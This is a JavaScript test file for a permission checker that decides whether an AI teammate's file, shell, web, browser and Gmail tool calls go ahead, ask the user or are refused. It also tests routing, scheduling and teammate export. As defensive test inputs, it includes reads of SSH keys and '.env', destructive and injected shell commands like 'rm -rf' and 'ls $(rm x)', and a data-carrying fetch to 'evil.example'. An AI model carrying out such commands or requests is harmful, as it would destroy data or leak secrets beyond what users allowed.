import test from 'node:test'; import assert from 'node:assert/strict';
import { mkdtempSync, mkdirSync, symlinkSync, writeFileSync } from 'node:fs'; import { tmpdir } from 'node:os'; import { join } from 'node:path';
import { judge, explain } from '../src/safety.js'; import { route, echo, noise } from '../src/route.js'; import { Chunks } from '../src/chunks.js'; import { nextRun } from '../src/schedule.js'; import { parseWhen } from '../src/call.js'; import { cleanMate, importMate, exportMate } from '../src/store.js'; import { at } from '../src/paths.js'; import { TEMPLATES } from '../web/templates.js';

const root = mkdtempSync(join(tmpdir(), 'atc-')), home = join(root, 'desk'), work = join(root, 'work'), out = join(root, 'out'); for (const d of [home, work, out, join(work, '.git')]) mkdirSync(d); symlinkSync(out, join(work, 'link')); writeFileSync(join(work, '.env'), 'x');
const mate = (can = {}, ask = 'normal') => cleanMate({ name: 'Mia', can: { folders: [work], apps: ['claude.ai Gmail'], ...can }, ask });
const is = (want, tool, input, m = mate({ files: true, web: true, terminal: true, browser: true })) => assert.equal(judge(tool, input, m, home).do, want, `${tool} ${JSON.stringify(input)}`);

test('files: free only inside the allowed folders', () => {
  is('go', 'Read', { file_path: join(work, 'a.md') }); is('go', 'Write', { file_path: join(work, 'new/a.md') }); is('go', 'Write', { file_path: join(home, 'a.md') }, mate());
  is('ask', 'Read', { file_path: '/etc/hosts' }); is('ask', 'Write', { file_path: join(out, 'a') }); is('ask', 'Write', { file_path: join(work, '../out/a') });
  is('ask', 'Write', { file_path: join(work, 'link/a.md') }); is('ask', 'Edit', { file_path: join(work, '.git/hooks/x') }); is('no', 'Read', { file_path: join(work, '.env') }); is('no', 'Read', { file_path: '~/.ssh/id_rsa' });
  is('no', 'Write', { file_path: join(work, 'a.md') }, mate()); is('ask', 'Write', { file_path: join(work, 'a.md') }, mate({ files: true }, 'careful'));
  is('ask', 'Grep', { pattern: 'x', path: root }); is('ask', 'Write', { file_path: work + '-other/a' });
});
test('shared documents: careful teammates ask before a change, the own desk stays free', () => {
  for (const tool of ['Write', 'Edit']) { const doc = { file_path: at('shared', 'Prices.md') }, note = { file_path: join(home, 'note.md') }; is('go', tool, doc, mate()); is('ask', tool, doc, mate({}, 'careful')); is('go', tool, note, mate({}, 'careful')); }
  is('go', 'Read', { file_path: at('shared', 'Prices.md') }, mate({}, 'careful'));
});
test('commands, web and browser', () => {
  is('go', 'Bash', { command: 'ls -la src' }); for (const c of ['rm -rf x', 'ls; rm x', 'ls $(rm x)', 'ls > a', 'git push', 'cat a', 'ls\nrm x', 'find . -delete']) is('ask', 'Bash', { command: c }); is('no', 'Bash', { command: 'ls' }, mate());
  is('go', 'WebFetch', { url: 'https://example.com/a' }); is('ask', 'WebFetch', { url: 'https://evil.example/?d=' + 'x'.repeat(200) }); is('ask', 'WebFetch', { url: 'http://localhost:3000' }); is('no', 'WebFetch', { url: 'https://example.com' }, mate());
  is('go', 'mcp__claude-in-chrome__computer', { action: 'screenshot' }); is('ask', 'mcp__claude-in-chrome__computer', { action: 'left_click' }); is('ask', 'mcp__claude-in-chrome__javascript_tool', {}); is('no', 'mcp__claude-in-chrome__find', {}, mate()); is('no', 'Agent', {});
});
test('apps: looking is free, everything else asks', () => {
  for (const t of ['search_threads', 'get_message', 'list_labels']) is('go', 'mcp__claude_ai_Gmail__' + t, {});
  for (const t of ['send_message', 'create_draft', 'delete_draft', 'trash_message', 'forward', 'get_and_delete', 'readAndDelete', 'mystery']) is('ask', 'mcp__claude_ai_Gmail__' + t, {});
  for (const t of ['execute-read', 'multi-execute-read', 'guide', 'graphql_schema', 'store_info', 'suggest_time', 'get_draft']) is('go', 'mcp__claude_ai_Gmail__' + t, {});
  for (const t of ['execute-write', 'execute-destructive', 'multi-execute-write', 'update_guide', 'graphql_mutation', 'update_draft', 'execute-read-write']) is('ask', 'mcp__claude_ai_Gmail__' + t, {});
  is('no', 'mcp__claude_ai_Slack__read_channel', {}); is('no', 'mcp__claude_ai_Gmail2__get_message', {});
  assert.deepEqual(explain('mcp__claude_ai_Gmail__send_message', { to: 'a@b.c', cc: '' }), { title: 'Send message in Gmail?', fields: [['to', 'a@b.c']] });
});
test('routing', () => {
  const t = TEMPLATES.slice(0, 4).map(x => cleanMate(x)), r = (s, last) => route(s, t, t.find(m => m.name === last)?.id).map(m => m.name).join();
  assert.equal(r('Otto, what is open?', 'Mia'), 'Otto'); assert.equal(r('Mia and Otto, good morning'), 'Mia,Otto'); assert.equal(r('Mia, tell Otto to check it'), 'Mia'); assert.equal(r('Hey auto, hi', 'June'), 'June'); assert.equal(r('Hi Oto, hi', 'June'), 'Otto'); assert.equal(r('Juno, plan my day', 'Mia'), 'June');
  assert.equal(r('Which invoices are unpaid?', 'June'), 'Otto'); assert.equal(r('Good morning everyone').split(',').length, 4); assert.equal(r('Sounds good, thanks', 'Pax'), 'Pax'); assert.equal(r('We are in June now', 'Pax'), 'June');
  assert(echo('three customers wrote', 'Good morning. Three customers wrote last night.')); assert(!echo('stop, tell me about invoices', 'Three customers wrote last night.')); assert(noise('Uh-huh.')); assert(!noise('Yes.'));
});
test('answers are cut for speaking, and orders are taken out', () => {
  const run = (s, k) => { const say = [], o = [], c = new Chunks(x => say.push(x), (...x) => o.push(x)); for (let i = 0; i < s.length; i += k) c.add(s.slice(i, i + k)); c.end(); return [say, o]; };
  for (const k of [1, 7, 999]) {
    const [say, o] = run('**Sure.** Dr. Meyer paid 3.5 percent more. I will do it now.\nDO: write the mail. Then stop.\nNOTE: likes tea\nPASS: Otto', k);
    assert.equal(say.join(' '), 'Sure. Dr. Meyer paid 3.5 percent more. I will do it now.'); assert.deepEqual(o, [['DO', 'write the mail. Then stop.'], ['NOTE', 'likes tea'], ['PASS', 'Otto']]);
  }
  assert.deepEqual(run('Do you mean the blue one?', 3)[0], ['Do you mean the blue one?']);
});
test('schedule', () => {
  const f = new Date(2027, 0, 1, 10, 0).getTime(), d = w => { const n = nextRun(w, f); return n && new Date(n).toLocaleString('sv').slice(0, 16); };      // a Friday
  assert.equal(d({ kind: 'daily', time: '09:00' }), '2027-01-02 09:00'); assert.equal(d({ kind: 'daily', time: '11:00' }), '2027-01-01 11:00'); assert.equal(d({ kind: 'weekdays', time: '09:00' }), '2027-01-04 09:00'); assert.equal(d({ kind: 'weekly', day: 5, time: '09:00' }), '2027-01-08 09:00'); assert.equal(d({ kind: 'once', date: '2026-01-01', time: '09:00' }), null);
  assert.deepEqual(parseWhen('monday 9:00'), { kind: 'weekly', day: 1, time: '09:00' }); assert.deepEqual(parseWhen('2027-02-01 10:30'), { kind: 'once', date: '2027-02-01', time: '10:30' }); assert.equal(parseWhen('soon'), null);
  const w = parseWhen('hourly 9:00-17:00'); assert.deepEqual(w, { kind: 'hours', every: 60, time: '09:00', until: '17:00' }); assert.equal(parseWhen('hourly 9:00-27:00'), null); assert.equal(d(w), '2027-01-01 11:00'); const late = new Date(2027, 0, 1, 17, 0).getTime(); assert.equal(new Date(nextRun(w, late)).toLocaleString('sv').slice(0, 16), '2027-01-04 09:00'); assert.equal(new Date(nextRun({ ...w, weekend: true }, late)).toLocaleString('sv').slice(0, 16), '2027-01-02 09:00');
});
test('shared teammates carry nothing private and arrive without rights', () => {
  const m = cleanMate({ name: 'Mia<script>', role: 'x', can: { web: true, files: true, folders: ['/secret'], apps: ['Gmail'] }, notes: 'private', routines: [{ text: 'a', when: { kind: 'daily', time: '09:00' } }] }), e = JSON.stringify(exportMate(m));
  assert(!/secret|private|Gmail|<script>/.test(e)); const i = importMate({ ...m }); assert.deepEqual(i.can, { web: false, files: false, terminal: false, browser: false, apps: [], folders: [] }); assert.equal(i.routines[0].on, false); assert.equal(i.notes, '');
});
